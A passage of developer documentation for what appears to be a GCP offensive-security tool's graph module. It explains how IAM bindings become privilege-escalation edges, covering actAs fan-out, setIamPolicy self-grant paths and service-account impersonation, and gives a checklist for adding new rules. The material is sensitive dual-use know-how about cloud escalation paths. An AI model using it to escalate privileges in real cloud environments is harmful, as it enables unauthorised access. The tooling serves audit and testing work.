**Currently gated rule:** `CAN_CREATE_SA_OIDC_TOKEN` (the only `include_all_only` rule in the current set).

---

## Inheritance and Ancestor Fan-Out

With `--expand-inherited`, an ancestor (org/folder) binding fans down to every descendant project and resource; each descendant binding node gets a `#src:<original-scope>` provenance suffix and its own dangerous edges (including `setIamPolicy` edges — e.g. an org-level `CAN_MODIFY_FOLDER_IAM` becomes an edge to every folder, not just the org node). Without the flag, the binding stays attached to the ancestor only.

| Scope of original binding | Without `--expand-inherited` | With `--expand-inherited` |
| --- | --- | --- |
| `organizations/ORG_ID` | One node at the org | Fans to all folders, projects, resources in the org |
| `folders/FOLDER_ID` | One node at the folder | Fans to all child projects and resources |
| `projects/PROJECT_ID` | One node at the project | No change (project is the leaf of inheritance) |

The full `#src:` provenance mechanics and usage guidance are canonical in [OpenGraph - Inheritance & Include-All](OpenGraph-Inheritance-and-Include-All).

---

## Collapsed Role Edges

For `roles/owner` / `roles/editor` grants, the individual dangerous-rule edges collapse into a single `ROLE_OWNER` / `ROLE_EDITOR` edge (carrying `dangerous_rule_names` / `dangerous_edge_types` / `dangerous_rule_descriptions` properties). By default these fan out only to service accounts and org/folder/project scope nodes — owner/editor hold `actAs` + `serviceAccountKeys.create`, so the SA edge and self-grant-at-scope edge are the real escalation; fan-out to other resources is trimmed unless `--include-resource-iam` is passed. Combo (`*_AS_SA`) edges are **exempt** from collapse, so they stay visible even when the grant source is `roles/owner`.

Full collapse mechanics and fan-out rationale are canonical in [OpenGraph - Node/Edge Tables > Collapsed role edges](OpenGraph-Node-Edge-Tables#user-content-collapsed-role-edges).

---

## actAs Fan-Out: SA-Level vs Project-Level Bindings

The `iam.serviceAccounts.actAs` permission can be granted at different scopes. This determines how many SAs the combo rule fans out to.

**SA-level binding** (on a specific `serviceAccount:<email>`):
- Only that one SA is a valid `act_as` target
- Graph: one combo binding → one SA
- Example: `roles/iam.serviceAccountUser` granted on `sa@example-project.iam.gserviceaccount.com`

**Project-level binding** (on `projects/<ID>`):
- ALL SAs in the project are valid `act_as` targets
- Graph: one combo binding → N SA targets (one per enumerated SA in the project)
- Example: `roles/iam.serviceAccountUser` granted on `projects/example-project`

**Cross-project SA** (SA in a different project than the resource):
- Blocked by default (`same_project_required: true`)
- Override: `--cross-sa-project-allowed <project_ids>` — enable only for projects where `iam.disableCrossProjectServiceAccountUsage` is confirmed disabled

---

## setIamPolicy Target Resolution

Rules for `setIamPolicy` permissions carry an `on` set to the **scope type** (`project` / `folder` / `org` / `service-account`), so the edge lands on the binding's own scope node (not on a separate resource).

| Rule | Binding scope | Graph target node |
| --- | --- | --- |
| `CAN_MODIFY_PROJECT_IAM` | Any project binding | `GCPProject` |
| `CAN_MODIFY_FOLDER_IAM` | Any folder binding | `GCPFolder` |
| `CAN_MODIFY_ORG_IAM` | Any org binding | `GCPOrganization` |
| `CAN_MODIFY_SA_IAM` | Project or SA binding | `GCPServiceAccount` (the SA itself) |
| `CAN_MODIFY_COMPUTE_INSTANCE_IAM` | Project or instance binding | `GCPComputeInstance` |
| `CAN_MODIFY_CLOUD_RUN_FUNCTION_IAM` | Project or function binding | `GCPCloudFunction` |
| `CAN_MODIFY_SECRET_MANAGER_SECRET_IAM` | Project or secret binding | `GCPSecret` |

`CAN_MODIFY_PROJECT_IAM` → `GCPProject`. The `GCPProject` node means "you can modify who has access to this project," which is an escalation path because you can grant yourself or others any role. It does NOT mean you already own a SA. Do not confuse "can modify project IAM" with "can impersonate a SA."

---

## Adding a New PE Rule — Checklist

### Step 1: Classify the rule type

| Signal | Rule type | `via` |
| --- | --- | --- |
| One permission → one edge → one target | Single-perm | (none) |
| Attacker CREATES a new resource + actAs | Combo | `capability` |
| Attacker UPDATES/uses an existing resource + actAs | Combo | `resource` |

### Step 2: Write the JSON

Add to the appropriate category (`priv_escalation` for SA impersonation and code-execution paths; `sensitive_resource_access` for data-read paths) in `og_defined_edges.json`.

Single-perm:
```json
"MY_NEW_RULE": {
  "permissions": ["some.service.permission"],
  "on": "resource-token",
  "description": "...",
  "example_command": "..."
}
```

Combo:
```json
"MY_NEW_COMBO_RULE": {
  "requires": [
    { "permissions": ["some.service.create"], "on": "resource-token" }
  ],
  "act_as": { "permissions": ["iam.serviceAccounts.actAs"], "on": "service-account" },
  "edge": "MY_NEW_COMBO_RULE",
  "via": "capability",
  "same_project_required": true,
  "description": "...",
  "example_command": "..."
}
```

The `edge` field should equal the rule name. No `edge_type` field — the terminal edge defaults to the rule name automatically.

### Step 3: For via=resource — add `on` to `requires` group

The `on` field MUST be present. Omitting it silently breaks the hop.

### Step 4: For via=resource with a new resource type — add RunsAs to stage 4

Add a `_add_<resource>_runs_as_edges()` function in `stage_4_resource_expansion.py` that parses the SA email from the row and emits `resource_node → RunsAs → principal_node`. Call it from the section that calls `_add_compute_executes_with_edges` and `_add_cloudrun_runs_as_edges`.

### Step 5: Add permissions to the role map

Every permission must appear in `gcpwn/mappings/og_permission_to_roles_map.json`. If missing, the rule is silently skipped.

```bash
echo "some.service.permission" >> scripts/build_predfined_perm_to_role_input.txt
./scripts/build_predefined_perm_to_roles.sh scripts/build_predfined_perm_to_role_input.txt >> additions.json
# Merge additions.json into og_permission_to_roles_map.json
```

### Step 6: Validate

```bash
modules run process_og_gcpwn_data --expand-inherited --reset --out test_output
# Then:
python3 -c "
import json
with open('test_output/opengraph_test_output.json') as f:
    g = json.load(f)
edges = g.get('graph', {}).get('edges', [])
my_edges = [e for e in edges if e.get('kind') == 'MY_NEW_RULE']
print(f'Found {len(my_edges)} MY_NEW_RULE edges')
for e in my_edges[:5]:
    print(e)
"
```

Check:
- Edge kind appears as the rule name
- Source node is `GCPIamSimpleBinding` (single-perm) or `GCPIamMultiBinding` (combo)
- Target for setIamPolicy is a scope node, not a SA node
- For combo via=capability: intermediate node has kind `GCPIamCapability`
- For combo via=resource: intermediate node is the real resource type

---

## Common Mistakes

| Mistake | Consequence | Fix |
| --- | --- | --- |
| `via=resource` requires group missing `on` field | `hop_selector` is empty; intermediate node resolves to project scope instead of the target resource | Add `"on": "<resource_token>"` to the `requires` group |
| `via=resource` rule for a resource type with no `RunsAs` in stage 4 | Path fires but the terminal edge has no endpoint; the path is orphaned | Add `_add_<resource>_runs_as_edges()` to `stage_4_resource_expansion.py` |
| Adding `edge_type` to a rule | The field does not exist in schema v5 rules; use `edge` for combo hop and leave terminal as default (= rule name) | Remove `edge_type`; set `edge` to the rule name |
| Placing `CAN_READ_SECRET_DATA` in `priv_escalation` | Rule is in `sensitive_resource_access` by design; placing it elsewhere breaks category filtering | Use the correct category key |
| `CAN_MODIFY_PROJECT_IAM` pointing at SA nodes | Wrong targets; the rule means "you can modify who has access to the project", not "you own SAs" | The rule's `on` is `"project"` — the binding's own scope (project) is the target |
| `example_command` module name with wrong suffix | `modules run` fails with module-not-found | Verify exact module name in `module_mappings.json` before writing |
| Permission missing from `og_permission_to_roles_map.json` | Rule silently skipped; no edges emitted | Run the mapping build script and merge output (see Adding a New Rule step 5) |

---

*For the full node/edge type table see [OpenGraph - Node/Edge Tables](OpenGraph-Node-Edge-Tables). For verbose rule form and scope tokens see [OpenGraph - Add Your Own Content](OpenGraph-Add-Your-Own-Content). For flags and usage see [OpenGraph Overview and Usage](OpenGraph-Overview-and-Usage).*
